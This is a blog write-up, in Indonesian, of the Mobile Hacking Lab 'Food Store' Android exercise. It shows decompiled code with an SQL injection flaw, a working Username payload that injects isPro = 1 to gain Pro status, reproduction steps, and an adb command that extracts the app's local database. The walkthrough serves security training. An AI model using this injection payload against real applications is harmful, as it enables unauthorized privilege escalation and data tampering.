---
title: 'Mobile Hacking Lab – Food Store: Local SQL Injection'
date: '2025-10-13T22:49:37+07:00'
lastmod: '2026-01-20T01:02:19+07:00'
url: /mobile-hacking-lab-food-store-local-sql-injection/
author: Danang Avan M
categories:
- Mobile Pentest
tags:
- Android Pentest
- Mobile Pentest
- OWASP Top 10
- SQL Injection
description: Lab Food Store mengandung kerentanan SQL Injection pada fungsi pendaftaran (addUser) yang menulis ke SQLite lokal. Aplikasi membentuk…
wp_id: 5097
cover:
  image: Blue-And-White-Modern-Website-Development-Service-Facebook-Ad.png
  alt: 'Mobile Hacking Lab – Food Store: Local SQL Injection'
  relative: true
authors:
- dalpan
---

[Lab *Food Store*](https://www.mobilehackinglab.com/course/lab-food-store) mengandung kerentanan SQL Injection pada fungsi pendaftaran (`addUser`) yang menulis ke SQLite lokal. Aplikasi membentuk `INSERT` SQL dengan *string concatenation* tanpa binding membuka peluang untuk menyisipkan value `isPro = 1` lewat field `username`. Pada writeup ini saya jelaskan analisis teknis, payload yang berhasil, langkah reproducible, metode verifikasi menggunakan `adb exec-out` + SQLite Viewer, dan bukti hasil eksploitasi.

**Analisis ringkas kode (hasil decompile) :**

```
// potongan relevan dari DBHelper.addUser (decompiled)
byte[] bytes = user.getPassword().getBytes(Charsets.UTF_8);
String encodedPassword = Base64.encodeToString(bytes, 0);
String Username = user.getUsername();
byte[] bytes2 = user.getAddress().getBytes(Charsets.UTF_8);
String encodedAddress = Base64.encodeToString(bytes2, 0);
String sql = "INSERT INTO users (username, password, address, isPro) VALUES ('" + Username
    + "', '" + encodedPassword + "', '" + encodedAddress + "', 0)";
db.execSQL(sql);
```

![](Screenshot-2025-10-14-114641-1.png)

Masalah utama: `Username` dimasukkan tanpa *parameter binding* -&gt; sumber klasik SQLi.

**Proof-of-Concept (PoC)**Payload yang bekerja (paste ke field *Username*)

```
van', 'cGFzczEyMw==', 'YWJj', 1); /*
```

![](Screenshot-2025-10-14-110606.png)

- **van** — username yang akan dibuat
- **cGFzczEyMw==** — Base64 dari *pass123* (password untuk login)
- **YWJj** — Base64 dari *abc* (address dummy)
- **1** — set `isPro = 1`
- `); /*` — menutup `VALUES(...)` dan membuka blok komentar sehingga sisa query yang otomatis ditambahkan DBHelper menjadi komentar

**Langkah reproduksi**

1. install APK Food Store.
2. Buka Sign Up, paste payload di atas ke **Username**. Isi *Password* dan *Address* sembarang untuk lolos validasi.
3. Tekan Sign Up → seharusnya muncul “User Registered Successfully”.
4. Login dengan `van` / `pass123` → aplikasi menampilkan *Pro User* (contoh: Credits: 10000).

![](Screenshot-2025-10-14-110835.png)

**Verifikasi sisi DB (forensic proof)**Langkah yang saya gunakan untuk bukti database (tanpa scripting tambahan):

1. Tarik file DB dari device (jalankan di PC):

```
adb exec-out run-as com.mobilehackinglab.foodstore cat /data/data/com.mobilehackinglab.foodstore/databases/userdatabase.db > userdatabase.db
```

2. Buka <https://sqliteviewer.app/> → upload `userdatabase.db`.
3. Periksa tabel `users` → kamu akan melihat record seperti:

   ```
   id | username | password      | address | isPro
   4  | van      | cGFzczEyMw==  | YWJj    | 1
   ```

   ![](Screenshot-2025-10-14-111803.png)
4. Decode Base64 untuk password: `cGFzczEyMw==` → *pass123*.

**Kesimpulan**Kasus *Food Store* menegaskan: pola coding sederhana (string concatenation -&gt; execSQL) dapat berujung pada eskalasi hak akses lokal. Perbaikan pada level kode mudah namun konsekuensi bisnis jika terjadi pada produk nyata sangat besar.

**Artifacts & commands**

- Payload (Username): `van', 'cGFzczEyMw==', 'YWJj', 1); /*`
- Pull DB: `adb exec-out run-as com.mobilehackinglab.foodstore cat /data/data/com.mobilehackinglab.foodstore/databases/userdatabase.db > userdatabase.db`
